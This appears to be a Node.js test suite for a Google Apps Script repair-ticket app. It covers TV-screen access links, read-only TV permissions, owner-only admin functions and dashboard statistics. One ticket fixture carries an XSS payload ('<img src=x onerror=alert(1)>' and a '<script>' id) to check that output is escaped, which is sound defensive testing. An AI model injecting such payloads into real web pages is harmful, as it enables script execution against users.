  assert.ok(String(after["เพิกถอน"]).startsWith("ใช่"), "เขียนลงช่อง เพิกถอน ตามหัวคอลัมน์จริง");
  assert.strictEqual(g.tvLinkLive_(g.tvRefOf_(after)), null);
  swap(5, 6); rows[1][5] = "";
  head = head.filter((x) => x !== "เพิกถอน"); rows.forEach((r) => r.splice(5, 1));
  assert.throws(() => g.revokeTvLink("L-002"), /ไม่มีคอลัมน์ "เพิกถอน"/, "หัวคอลัมน์หาย = ปฏิเสธ ไม่เขียนมั่ว");
  head = H.slice();

  // ใช้จากปุ่ม "เรียกใช้" ใน editor (ไม่มีอาร์กิวเมนต์) · เพิกถอนทั้งหมด
  g.Session = who("a@x"); assert.throws(() => g.makeTvLink(), /เฉพาะเจ้าของสคริปต์/); assert.throws(() => g.revokeAllTvLinks(), /เฉพาะเจ้าของสคริปต์/);
  g.Session = who("owner@x");
  const url3 = g.makeTvLink();
  assert.match(url3, /^https:\/\/x\/exec\?tv=1&k=tv[0-9a-f]{32}$/);
  assert.strictEqual(g.partsRead_().pop()["ชื่อจอ"], "จอทีวีโรงงาน");
  const tok3 = g.apiTvLogin(url3.split("k=")[1]).token;
  assert.ok(g.requireAuth_(tok3, undefined, true));
  assert.match(g.revokeAllTvLinks(), /เพิกถอน .*L-003.* แล้ว/);
  assert.throws(() => g.requireAuth_(tok3, undefined, true), /เพิกถอนหรือหมดอายุ/);
  assert.strictEqual(g.revokeAllTvLinks(), "ไม่มีลิงก์ที่ยังใช้ได้");
}

// ═══ R&D บนจอ TV: โปรเจค/งานย่อย · งานส่ง Lab (ไม่มีค่าใช้จ่าย/ลิงก์) · มาตรฐาน — ไม่มีค่าใช้จ่าย/ไฟล์ PDF ──
{
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD, [g.SHEET_RDSTD]: g.RDSTD_HEAD, [g.SHEET_RDEXP]: g.RDEXP_HEAD, [g.SHEET_RDFILE]: g.RDFILE_HEAD };
  const fk = {};
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n], getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; }, appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" };
  g.requireAuth_ = (t, m, ro) => { if (user.role === "TV" && !ro) throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว"); return Object.assign({}, user); };
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n); g.writeAudit_ = () => {};
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => "2026-10-20"; g.usersNow_ = () => ({ "r@x": { name: "หัวหน้า", role: "TECH", perms: "RD", active: true } });
  const J = (o) => JSON.parse(JSON.stringify(o));
  const pid = J(g.apiRdSaveProject("t", { name: "โปรเจค", type: "สินค้าใหม่", owner: "หัวหน้า" }))["รหัสโปรเจค"];
  g.apiRdSaveTask("t", { project: pid, name: "งาน" });
  g.apiRdSaveStd("t", { code: "STD-1", name: "มาตรฐาน", tests: "ทดสอบ", criteria: "เกณฑ์", equip: "เครื่องมือ" });
  const lab = J(g.apiRdSaveLab("t", { project: pid, tests: "ทดสอบ", lab: "Lab", cost: 3500, url: "https://lab.example/report", result: "ผ่าน", stds: "STD-1" }))["รหัสตัวอย่าง"];
  g.apiRdSaveExp("t", { date: "2026-10-19", project: pid, cat: "วัตถุดิบ", desc: "ซื้อ", amount: 999 });
  fk[g.SHEET_RDFILE] = fake(g.SHEET_RDFILE); fk[g.SHEET_RDFILE].rows.push(["RD-F-2610-001", lab, "ผล.pdf", 10, "h", "FILE1", "ปกติ", "", "หัวหน้า", ""]);
  g.DriveApp = { getFileById: () => ({ getBlob: () => ({ getBytes: () => [37, 80] }) }) }; g.Utilities = { base64Encode: () => "JVA=" };

  const full = J(g.apiRdBoard("t"));
  assert.ok(full.exps.length === 1 && full.files.length === 1 && full.labs[0]["ค่าใช้จ่าย"] == 3500, "ผู้มีสิทธิ์ RD เห็นครบเหมือนเดิม");
  user = { name: "จอ TV", email: "tv-link:L-001", role: "TV", perms: "" };
  const tv = J(g.apiRdBoard("t"));
  assert.strictEqual(tv.level, "tv");
  assert.strictEqual(tv.projects.length, 1); assert.strictEqual(tv.tasks.length, 1); assert.strictEqual(tv.stds.length, 1); assert.strictEqual(tv.labs.length, 1);
  assert.strictEqual(tv.stds[0]["เกณฑ์"], "เกณฑ์", "รายละเอียดมาตรฐาน (ทดสอบอะไร/เกณฑ์/เครื่องมือ) TV เห็นครบ");
  assert.strictEqual(tv.labs[0]["ผลโดยย่อ"], "ผ่าน"); assert.strictEqual(tv.labs[0]["มาตรฐาน"], "STD-1");
  assert.ok(!("ค่าใช้จ่าย" in tv.labs[0]) && !("ลิงก์รายงาน" in tv.labs[0]), "ใบส่ง Lab ของ TV ไม่มีค่าใช้จ่ายและลิงก์รายงาน");
  assert.deepStrictEqual([tv.exps, tv.files, tv.people], [[], [], []], "TV ไม่เห็นค่าใช้จ่าย/ไฟล์ PDF/รายชื่อผู้รับผิดชอบ");
  assert.ok(!JSON.stringify(tv).includes("999") && !JSON.stringify(tv).includes("lab.example") && !JSON.stringify(tv).includes("3500") && !JSON.stringify(tv).includes("FILE1"), "ไม่มีค่าที่ตัดออกหลุดไปในส่วนอื่น");
  assert.throws(() => g.apiRdGetFile("t", "RD-F-2610-001"), /เปิดไฟล์ PDF ไม่ได้/, "TV เปิด PDF ผล Lab ไม่ได้");
  user.role = "TECH"; user.perms = "RD";
  assert.ok(g.apiRdGetFile("t", "RD-F-2610-001").b64, "ผู้มีสิทธิ์ยังเปิดได้ตามเดิม");
  assert.strictEqual(fk[g.SHEET_RDLAB].rows[0][g.RDLAB_HEAD.indexOf("ค่าใช้จ่าย")], 3500, "ข้อมูลต้นฉบับในชีตไม่ถูกแก้โดยการตัดฝั่งอ่าน");
  // หน้าเว็บ: ซ่อนค่าใช้จ่าย/เครื่องคำนวณสำหรับ TV
  const app = fs.readFileSync("gas/app.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/body\.classList\.toggle\("rd-tv", RD\.level === "tv"\)/.test(app) && /body\.rd-tv #tab-rd \[data-rdcost\]/.test(css) && /rd-tv #tab-rd #rdSubs \[data-rdsub="exp"\]/.test(css) && /rd-tv #tab-rd #rdSubs \[data-rdsub="calc"\]/.test(css));
  assert.ok(app.includes('if (RD.level === "tv" && (RD.sub === "exp" || RD.sub === "calc" || RD.sub === "docs")) RD.sub = "proj";'), "TV เห็นแค่โปรเจค/ส่ง Lab/มาตรฐาน — ไม่เห็นค่าใช้จ่าย สูตร และเอกสารแนบ");
}

// ═══ ตรวจสิทธิ์รอบ TV: บทบาทพิมพ์ผิด · ฟังก์ชันงานเจ้าของระบบ · อีเมลยกระดับ ═══
{
  const code = ["Code.gs", "Forms.gs", "ManualsSeed.gs", "PartsSeed.gs"].filter((f) => fs.existsSync("gas/" + f)).map((f) => fs.readFileSync("gas/" + f, "utf8")).join("\n");
  const g = {};
  vm.runInNewContext(code, g);
  // บทบาท: ตัดช่องว่าง/ตัวพิมพ์ · ว่าง = TECH · ที่ไม่รู้จักถูกปฏิเสธ (เดิม "TV " หลุดเป็นช่างเต็มสิทธิ์ผ่าน requireAuth_(token) เฉย ๆ)
  assert.deepStrictEqual(["TV", " tv ", "TV\t", "", null, " ", "Lead"].map(g.roleOf_), ["TV", "TV", "TV", "TECH", "TECH", "TECH", "LEAD"]);
  ["TV", "TECH", "MT", "LEAD", "ENG", "ADMIN"].forEach((r) => assert.strictEqual(g.knownRole_(r), true, r));
  ["ทีวี", "TVV", "__proto__", "constructor", "toString", "RD", ""].forEach((r) => assert.strictEqual(g.knownRole_(r), false, "ต้องไม่รู้จัก: " + r));
  g.userFromToken_ = () => ({ email: "x@x", name: "x", role: "ทีวี" });
  g.usersNow_ = () => ({ "x@x": { name: "x", role: "ทีวี", active: true, perms: "" } });
  assert.throws(() => g.requireAuth_("t"), /บทบาทของบัญชีนี้ไม่ถูกต้อง/, "บทบาทที่ไม่รู้จักผ่านไม่ได้แม้ฟังก์ชันไม่ระบุ minRole");
  assert.throws(() => g.requireAuth_("t", undefined, true), /บทบาทของบัญชีนี้ไม่ถูกต้อง/);
  // TV ไม่อยู่ในรายชื่อทีมที่มอบหมายงาน
  g.readSheet_ = () => [{ "ชื่อ-นามสกุล": "จอทีวี", "ใช้งาน": "ใช่", "บทบาท": "TV ", "อีเมล": "tv@x" }, { "ชื่อ-นามสกุล": "ช่าง", "ใช้งาน": "ใช่", "บทบาท": "tech", "อีเมล": "t@x" }];
  assert.deepStrictEqual(g.team_().map((x) => x.name), ["ช่าง"], "บัญชี TV ไม่ใช่คน — ไม่ขึ้นในรายชื่อมอบหมาย/อีเมลแจ้งเตือน");
  // งานเจ้าของระบบ: ผู้ไม่ล็อกอิน/คนอื่นเรียกไม่ได้ ก่อนแตะข้อมูล
  g.sheet_ = () => { throw new Error("ห้ามแตะชีต"); }; g.readSheet_ = () => { throw new Error("ห้ามอ่านชีต"); };
  g.MailApp = { sendEmail: () => { throw new Error("ห้ามส่งเมล"); } }; g.GmailApp = g.MailApp;
  const who = (a) => ({ getActiveUser: () => ({ getEmail: () => a }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) });
  ["", "someone@x"].forEach((a) => {
    g.Session = who(a);
    ["sourceAudit", "techAudit", "dataIssues", "checkDataQuality", "importLegacy", "escalateOverdue", "makeParamForms", "addInspectorToCheckForms", "formEntryIds", "registerManuals", "seedPartDemo"]
      .filter((fn) => typeof g[fn] === "function").forEach((fn) => assert.throws(() => g[fn]([{ ticket_id: "ปลอม" }]), /เฉพาะเจ้าของสคริปต์/, fn + " (" + (a || "ไม่ล็อกอิน") + ")"));
  });
  // escalateOverdue ไม่รับแถวจากภายนอก — ตัวที่รับแถวอยู่ในฟังก์ชันภายในที่เรียกไม่ได้จากเว็บ
  assert.ok(/function escalateOverdue\(\) \{ ownerOnly_\(\); return escalateOverdueRun_\(\); \}/.test(code));
  assert.ok(!/function escalateOverdue\(rows\)/.test(code));
}

// ═══ โหมดทีวี ฝั่งหน้าเว็บ (?tv=1 / UA BRTTV) ═══
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8"), code = fs.readFileSync("gas/Code.gs", "utf8");
  // รายการ api ที่หน้าเว็บอนุญาตให้ TV เรียก ต้องตรงกับ server (ประกาศอ่านอย่างเดียว) + api สาธารณะที่ไม่ขอ token
  const clientList = JSON.parse(app.match(/const TV_READ = (\[[^\]]*\]);/)[1].replace(/\s+/g, " ")).sort();
  const serverRead = [...code.matchAll(/^function (api\w+)\(([^)]*)\)/gm)].filter((m) => /^token\b/.test(m[2])).map((m) => m[1]).filter((n) => {
    const i = code.indexOf("function " + n + "("), j = code.indexOf("\nfunction ", i + 10), body = code.slice(i, j > 0 ? j : code.length);
    return /requireAuth_\(token[^)]*, true\)/.test(body) || /requireRd_\(token, false\)/.test(body) || /verify_\(token\)/.test(body) || n === "apiGetConfig";
  }).filter((n) => !/^apiIso|^apiTicketMoves$|^apiPmMaster$/.test(n));   // apiIso*/apiTicketMoves เปิดให้ DCC อ่าน (readOnlyOk) แต่ปฏิเสธ TV ภายในฟังก์ชัน — จึงไม่อยู่ในรายการของทีวี
  assert.deepStrictEqual(clientList, [...new Set([...serverRead, "apiLogin", "apiTvLogin", "apiTvStart", "apiGetPM", "apiPmCounts", "apiPlantBoard"])].sort(), "TV_READ ฝั่งหน้าเว็บต้องตรงกับฝั่ง server");
  ["apiCreateTicket", "apiSendFeedback", "apiVerifyTicket", "apiUpdateTicket", "apiAddTicketNote", "apiSetMachineStatus"].forEach((n) => assert.ok(!clientList.includes(n), n + " ห้ามอยู่ในรายการของ TV"));

  // โหมดทีวีเปิดเฉพาะ ?tv=1 / UA BRTTV — ไม่มีปุ่มสลับบนคอม · ไม่มีอะไรเปลี่ยนเมื่อไม่ใช่ทีวี
  assert.ok(/const TV_URL = TV_DS\.tv === "1" \|\| \(typeof navigator !== "undefined" && \/BRTTV\/i\.test\(navigator\.userAgent\)\);/.test(app));
  assert.ok(!app.includes("mt_tvmode") && !idx.includes('id="tvBtn"'), "ต้องไม่มีปุ่ม/ค่าที่ทำให้คอมเข้าโหมดทีวีโดยไม่มี ?tv=1");
  assert.ok(/function initTv\(\) \{[\s\S]{0,200}if \(!TV_URL\) return;/.test(app), "ไม่ใช่ทีวี = initTv ไม่ผูกอะไรเลย");
  assert.ok(/const isTV = \(\) => !!ME && ME\.role === "TV";/.test(app) && /isTV\(\) && TV_READ\.indexOf\(fn\) < 0\) return reject/.test(app), "gs() กัน api นอกรายการสำหรับ TV");
  assert.ok(/document\.body\.classList\.toggle\("ro-mode", isTV\(\) \|\| TV_URL\)/.test(app), "ทีวีเป็นจอดูข้อมูล: ซ่อนปุ่มเขียน/ล็อกอินทั้งหมด (ไม่มีฟอร์มแจ้งซ่อมบนทีวี)");
  assert.ok(!/tvFormPickers|tvPickFor|tv-picks/.test(app + css), "ทีวีไม่แจ้งซ่อม — ไม่มีตัวเลือกฟอร์มแจ้งซ่อม");
  // server ส่งแฟลกเข้า template แบบกรองรูปแบบ
  assert.ok(code.includes("t.tvFlag = String(q.tv || '') === '1' ? '1' : '';") && code.includes("t.tvKey = /^tv[0-9a-f]{32}$/.test(String(q.k || '')) ? String(q.k) : '';"));
  assert.ok(idx.includes('data-tv="<?= tvFlag ?>" data-tv-key="<?= tvKey ?>">'));
  ["tv-nav", 'id="tab-tv"', 'id="tvBoard"', 'id="tvBar"', 'id="tvStat"', 'id="tvHint"', 'id="tvDots"'].forEach((k) => assert.ok(idx.includes(k), "index.html ต้องมี " + k));
  // CSS: กฎโหมดทีวีทุกข้อต้องอยู่ใต้ scope ของทีวี (ไม่รั่วไปกระทบคอม/มือถือ)
  const tvCss = css.slice(css.indexOf("/* โหมดทีวี (?tv=1"), css.indexOf("</style>", css.indexOf("/* โหมดทีวี (?tv=1")));
  tvCss.replace(/\/\*[\s\S]*?\*\//g, "").split("}").map((r) => r.split("{")[0].trim()).filter(Boolean).forEach((sel) =>
    sel.split(",").map((x) => x.trim()).forEach((x) => assert.ok(/^(html\.tv-mode|body\.tv-mode|body\.rd-tv|\.tv-|\.tvc-|\.tab-btn\.tv-nav|\.tvb-|\.tvh-|\.tvm-|\.tvg-|#tvHint)/.test(x), "กฎ CSS ทีวีหลุด scope: " + x)));
  assert.ok(/html\.tv-mode :focus-visible \{ outline: 5px solid #00E26B/.test(css), "กรอบโฟกัสเขียวสว่างหนา ≥ 4px");
  assert.ok(/html\.tv-mode \*[^{]*\{ animation: none !important; transition: none !important; box-shadow: none !important;[^}]*backdrop-filter: none !important/.test(css), "ทีวี RAM 1 GB: ไม่มี animation/เงา/blur");
  assert.ok(/html\.tv-mode \{ font-size: clamp\(16px, 1\.46vw, 40px\); \}/.test(css), "ตัวอักษร 28px ที่จอ 1920 (ขนาดตามความกว้างจอ ไม่ตายตัวเป็นพิกเซล)");
  // บัญชี TV ไม่ใช่การซ่อนอย่างเดียว: ซ่อนเมนูเขียนทุกตัว
  ["create", "mine", "feedback", "qr"].forEach((t) => assert.ok(css.includes('body.ro-mode .tab-btn[data-tab="' + t + '"]'), "บัญชี TV ต้องซ่อนเมนู " + t));
  // token บัญชี TV (แบบพิมพ์ PIN) เก็บถาวรเฉพาะบทบาท TV · ออกจากระบบ/หมดอายุแล้วล้าง
  assert.ok(/role === "TV"\) localStorage\.setItem\(TV_KEY/.test(app) && /else localStorage\.removeItem\(TV_KEY\)/.test(app));
  assert.ok(/function dropToken\(\)[\s\S]{0,400}localStorage\.removeItem\(TV_KEY\)/.test(app));
  assert.ok(/function showWelcome\(user\) \{\s*\n\s*if \(isTV\(\)\) return false;/.test(app));
  // คีย์ลิงก์ไม่ถูกเก็บถาวรที่ไหนเลย (อยู่ใน URL ที่แอปทีวีถือ) · token แลกใหม่เองทุก 5 ชม.
  assert.ok(!/localStorage\.setItem\([^)]*TV_LINKKEY/.test(app) && !/sessionStorage\.setItem\([^)]*TV_LINKKEY/.test(app));
  assert.ok(/Date\.now\(\) - TV\.sessionAt > 5 \* 3600e3/.test(app));
  // Back/ประวัติ + รีโมต
  ["popstate", "history.pushState", "history.back()", "el.inert = open.length > 0", "TV_FOCUSABLE"].forEach((k) => assert.ok(app.includes(k), "รีโมต/Back ต้องมี " + k));
  // ไม่หมุนไปหน้ากราฟ (RAM)
  assert.deepStrictEqual([...app.match(/const TV_SCREENS = \[(.*)\];\s*const TV_ROTATE/)[1].matchAll(/\["(\w+)", "/g)].map((m) => m[1]), ["home", "tickets", "pm", "machines", "rd"], "หน้าจอทีวีที่ออกแบบเอง 5 หน้า — ไม่หมุนไปหน้ากราฟของเว็บเดิม");
  assert.ok(/body\.tv-mode #sidebar, body\.tv-mode \.app-header/.test(css) && idx.includes('id="tvTabs"'), "โหมดทีวีซ่อนเมนูซ้าย/หัวเว็บเดิม ใช้แถบเมนูบนของทีวี");

  // ── ตรรกะหน้าจอทีวี: ดึงฟังก์ชันจาก app.html มารันใน vm ──
  const pickFn = (name) => app.match(new RegExp("function " + name + "\\([^)]*\\) \\{[\\s\\S]*?\\n\\}\\n"))[0];
  const pickConst = (name) => app.match(new RegExp("const " + name + " = [^\\n]*\\n"))[0];
  const esc = (x) => String(x == null ? "" : x).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/"/g, "&quot;");
  const STATUS = { WAIT: "รอซ่อม", REPAIR: "กำลังซ่อม", OUT: "ส่งซ่อมภายนอก", VERIFY: "รอฝ่ายผลิตตรวจสอบ", DONE: "ซ่อมเสร็จสมบูรณ์", CANCEL: "ยกเลิก" };
  const MON = JSON.parse(app.match(/const TV_MON = (\[[^\]]*\]);/)[1]);
  const now = Date.now(), DAY = 864e5, nd = new Date(), y0 = nd.getFullYear(), m0 = nd.getMonth();
  const mk = (id, status, pri, extra) => Object.assign({ ticket_id: id, status, priority: pri, machine_name: "M-" + id, description: "d" + id }, extra);
  const mkCtx = (extra) => vm.createContext(Object.assign({
    CONFIG: { slaHours: 72 }, PRIORITY_DEFAULT: "ปกติ", STATUS, TV: { hFilter: "", hPage: 0, hPages: 1, okAt: 1 }, TV_HPAGE: 5, TV_MON: MON,
    tt: (a) => a, esc, live: (l) => l.filter((t) => t.status !== "ยกเลิก"),
    priRank: (p) => ({ "วิกฤต": 1, "ด่วน": 2, "ปกติ": 3, "ไม่เร่งด่วน": 4 }[p] || 3),
    isOverdue: (t) => !!t.late, elapsedHours: (t) => t.age || 0,
    nameList: (s) => String(s || "").split(",").map((x) => x.trim()).filter(Boolean),
    waitHours: (t) => (t.completed_at ? (new Date(t.completed_at) - new Date(t.created_at)) / 36e5 : null),
    breakdownSpan: (list, win, kind) => ({ hours: 41.4 + (win.month || 0) / 100, win, kind, n: list.length }), periodWindow: (p) => p,
    tickets: [], money: (n) => String(n)
  }, extra));
  const load = (ctx, names, call) => vm.runInContext(["tvLoading", "tvUrgency"].map(pickConst).join("").replace(/const /g, "var ") + names.map(pickFn).join("\n") + "\n" + call, ctx);

  // รายการงานซ่อม: เรียงเร่งด่วนก่อน · แบ่งหน้าละ 5 · กรองสถานะ · ปิดงาน 30 วัน · escape
  const ticketList = () => [mk("A1", "รอซ่อม", "ปกติ"), mk("A2", "รอซ่อม", "ด่วน"), mk("A3", "กำลังซ่อม", "วิกฤต", { age: 5 }), mk("A4", "กำลังซ่อม", "ปกติ", { late: true, age: 99 }),
    mk("A5", "ส่งซ่อมภายนอก", "ปกติ"), mk("A6", "รอฝ่ายผลิตตรวจสอบ", "ปกติ"), mk("A7", "ยกเลิก", "วิกฤต"),
    mk("D1", "ซ่อมเสร็จสมบูรณ์", "วิกฤต", { completed_at: new Date(now - 2 * DAY).toISOString() }), mk("D2", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { completed_at: new Date(now - 40 * DAY).toISOString() }),
    mk("X<script>", "รอซ่อม", "ด่วน", { description: "<img src=x onerror=alert(1)>" })];
  const rowsOf = (html) => [...html.matchAll(/data-tvrow="([^"]+)"/g)].map((m) => m[1]);
  let ctx = mkCtx({ tickets: ticketList() });
  const T = (hf, hp) => { ctx.TV.hFilter = hf; ctx.TV.hPage = hp; return load(ctx, ["tvStatusTiles", "tvTicketsHtml"], "tvTicketsHtml()"); };
  let h = T("", 0);
  assert.deepStrictEqual(rowsOf(h), ["A3", "A2", "X&lt;script>", "A4", "A1"], "หน้า 1: วิกฤต → ด่วน → เลยกำหนด → ปกติ · ไม่เอาใบยกเลิก/เสร็จแล้ว");
  assert.ok(h.includes("7 งาน") && h.includes("หน้า 1/2") && ctx.TV.hPages === 2, "7 ใบเปิด → 2 หน้า (5 + 2)");
  assert.ok(!h.includes("<script>") && !h.includes("<img src=x"), "ข้อความจากผู้ใช้ต้องผ่าน esc()");
  assert.ok(/tvh-age tvh-late">4 วัน/.test(h) && /tvh-age">0 วัน/.test(h) && h.includes("ยังไม่มอบหมาย"), "อายุงานเป็นวัน (เลยกำหนด = แดง) · ไม่มีผู้รับผิดชอบ = ยังไม่มอบหมาย");
  assert.ok(/tvh-st tvh-st-repair">กำลังซ่อม/.test(h), "ป้ายสถานะมีชื่อสถานะกำกับ");
  assert.deepStrictEqual(rowsOf(T("", 1)), ["A5", "A6"]);
  assert.ok(T("", 9) && ctx.TV.hPage === 0, "หน้าเกินช่วง (ข้อมูลลด) → กลับหน้า 1");
  assert.deepStrictEqual(rowsOf(T("รอซ่อม", 0)), ["A2", "X&lt;script>", "A1"], "กรองสถานะ");
  assert.deepStrictEqual(rowsOf(T("ซ่อมเสร็จสมบูรณ์", 0)), ["D1"], "การ์ดเสร็จ = งานที่ปิดใน 30 วัน (D2 เก่าเกิน)");
  assert.ok(T("ส่งซ่อมภายนอก", 0).includes("<h3>ส่งซ่อมภายนอก</h3>"), "หัวรายการบอกสถานะที่กรอง");
  ctx.TV.okAt = 0; assert.ok(T("", 0).includes("กำลังโหลด…") && rowsOf(T("", 0)).length === 0, "ยังไม่มีข้อมูล = กำลังโหลด (ไม่ใช่ไม่มีงาน)");

  // ภาพรวม: การ์ด 5 ใบ (นับต่อสถานะ · เสร็จเฉพาะ 30 วัน) + สรุปรายเดือน
  const iso = (mo, d, hh) => new Date(y0, m0 - mo, d, hh || 12).toISOString();
  const mon = [
    mk("C1", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { machine_name: "A", created_at: iso(0, 10), completed_at: iso(0, 12), cost: 1000 }),
    mk("C2", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { machine_name: "A", created_at: iso(0, 10), completed_at: iso(0, 14) }),
    mk("C3", "รอซ่อม", "ปกติ", { machine_name: "B", created_at: iso(0, 11), cost: 500 }), mk("C4", "กำลังซ่อม", "ปกติ", { machine_name: "A", created_at: iso(0, 11) }),
    mk("C5", "ส่งซ่อมภายนอก", "ปกติ", { machine_name: "C", created_at: iso(0, 11) }),
    mk("P1", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { machine_name: "A", created_at: iso(1, 5), completed_at: iso(1, 6), cost: 200 }), mk("P2", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { machine_name: "A", created_at: iso(2, 5), completed_at: iso(1, 20) }),
    mk("O1", "ซ่อมเสร็จสมบูรณ์", "ปกติ", { machine_name: "A", created_at: iso(8, 5), completed_at: iso(8, 6) }),
    mk("K1", "ยกเลิก", "ปกติ", { machine_name: "A", created_at: iso(0, 11), cost: 9999 })];
  ctx = mkCtx({ tickets: mon });
  const S = load(ctx, ["tvStatusTiles", "tvMonthStats"], "tvMonthStats()");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(S.months.map((m) => m.label))), [5, 4, 3, 2, 1, 0].map((i) => MON[new Date(y0, m0 - i, 1).getMonth()]), "6 เดือนล่าสุด เดือนปัจจุบันอยู่ท้าย");
  assert.deepStrictEqual([S.cur.opened, S.cur.closed], [5, 2], "เดือนนี้แจ้ง 5 (ไม่นับใบยกเลิก) ปิด 2 ใบ");
  assert.deepStrictEqual([S.months[4].opened, S.months[4].closed], [1, 2], "เดือนก่อน: แจ้ง 1 · ปิด 2 (P2 แจ้งสองเดือนก่อน ปิดเดือนก่อน — นับเข้าเดือนที่ปิด)");
  assert.strictEqual(S.months[3].opened, 1);
  assert.ok(Math.abs(S.days - 3) < 0.01, "เวลาซ่อมเฉลี่ย = เฉลี่ยแจ้ง→ปิดของใบที่ปิดเดือนนี้ (C1 2 วัน · C2 4 วัน): " + S.days);
  assert.deepStrictEqual(JSON.parse(JSON.stringify(S.top)), [["A", 3], ["B", 1], ["C", 1]], "เครื่องซ่อมบ่อย 3 อันดับ (เท่ากันเรียงชื่อ)");
  assert.ok(Math.abs(S.down - (41.4 + S.cur.m / 100)) < 1e-9 && S.months.length === 6, "ชั่วโมงเครื่องหยุดใช้ breakdownSpan เดียวกับหน้า KPI (หน้าต่างเวลาของเดือนนั้น)");
  // ข้อมูลต่อเดือน (ทั้ง 6): แจ้ง · ปิด · เวลาซ่อมเฉลี่ย · ชั่วโมงหยุด · เครื่องซ่อมบ่อย 3 อันดับ
  S.months.forEach((m) => assert.ok(Math.abs(m.down - (41.4 + m.m / 100)) < 1e-9, "ชั่วโมงหยุดคำนวณด้วยหน้าต่างของเดือน " + m.label));
  const dd = (a, b) => (new Date(b) - new Date(a)) / DAY, byId = (id) => mon.filter((x) => x.ticket_id === id)[0];
  assert.ok(Math.abs(S.months[4].days - (dd(byId("P1").created_at, byId("P1").completed_at) + dd(byId("P2").created_at, byId("P2").completed_at)) / 2) < 1e-6, "เดือนก่อน: เวลาซ่อมเฉลี่ยของใบที่ปิดในเดือนนั้น");
  assert.deepStrictEqual(JSON.parse(JSON.stringify([S.months[4].top, S.months[3].top, S.months[3].days, S.months[0].top, S.months[0].days])), [[["A", 1]], [["A", 1]], null, [], null], "อันดับเครื่องต่อเดือน (เดือนที่ไม่มีงาน = ว่าง/ไม่มีค่าเฉลี่ย)");
  assert.deepStrictEqual([S.cur.cost, S.months[4].cost, S.months[0].cost], [1500, 200, 0], "ค่าใช้จ่ายรวมต่อเดือน = ผลรวมช่อง cost ของใบที่แจ้งในเดือนนั้น (ไม่นับใบยกเลิก)");
  assert.ok(/class="tvm-st tvm-wide"><span>ค่าใช้จ่ายรวม<\/span><b>1500 บาท<\/b>/.test(load(ctx, ["tvStatusTiles", "tvMonthStats", "tvBoardHtml"], "tvBoardHtml()")), "แผงขวาโชว์ค่าใช้จ่ายรวมของเดือนที่เลือก");
  assert.strictEqual(load(ctx, ["tvStatusTiles", "tvMonthStats"], "tvMonthStats(3)").cur.label, S.months[3].label, "เลือกเดือนที่ 3 → แผงขวาใช้เดือนนั้น");
  assert.strictEqual(load(ctx, ["tvStatusTiles", "tvMonthStats"], "tvMonthStats(9)").sel, 5, "ค่าเดือนนอกช่วง = เดือนนี้");
  h = load(ctx, ["tvStatusTiles", "tvMonthStats", "tvBoardHtml"], "tvBoardHtml()");
  const num = (k) => +new RegExp('tvh-' + k + '"[^>]*><span class="tvh-lab">[^<]*</span><b class="tvh-num">(\\d+)</b>').exec(h)[1];
  assert.deepStrictEqual(["wait", "repair", "out", "verify"].map(num), [1, 1, 1, 0], "รอซ่อม1 กำลังซ่อม1 ภายนอก1 ตรวจ0 (ใบยกเลิกไม่นับ)");
  assert.strictEqual(num("done"), mon.filter((t) => t.status === STATUS.DONE && (!t.completed_at || new Date(t.completed_at).getTime() >= now - 30 * DAY)).length, "เสร็จ = ใบที่ปิดใน 30 วันล่าสุด");
  assert.ok(/data-tvtile="ซ่อมเสร็จสมบูรณ์"/.test(h), "การ์ดทุกใบ (รวมเสร็จแล้ว) กด OK ได้");
  assert.ok(h.includes("สรุปงานซ่อมรายเดือน") && h.includes("3.0 วัน") && h.includes(Math.round(41.4 + S.cur.m / 100) + " ชม.") && (h.match(/class="tvm-mg/g) || []).length === 6 && h.includes('class="tvm-mg tvm-sel" tabindex="0" data-tvmon="5"'), "แผงสรุป: กราฟ 6 เดือน เดือนปัจจุบันเน้น · เวลาซ่อมเฉลี่ย · ชั่วโมงหยุด");
  assert.ok(!h.includes("tvh-row") && !h.includes("data-tvrow"), "ภาพรวมไม่มีรายการงาน (อยู่หน้างานซ่อม)");
  assert.strictEqual((h.match(/tabindex="0" data-tvmon="\d"/g) || []).length, 6, "แท่งเดือนทั้ง 6 โฟกัสได้ด้วยรีโมต");
  assert.ok(/<h2>เดือนนี้ \(/.test(h), "เดือนปัจจุบัน = ชื่อแผง \"เดือนนี้\"");
  // เลือกเดือนอื่น: แผงขวาเปลี่ยนตามเดือนนั้นทันที · ชื่อแผง "เดือน (<ชื่อ>)" · แท่งที่เลือกไฮไลต์ · การ์ดสถานะยังเป็นสถานะปัจจุบัน
  ctx.TV.selM = 3;
  const h3 = load(ctx, ["tvStatusTiles", "tvMonthStats", "tvBoardHtml"], "tvBoardHtml()");
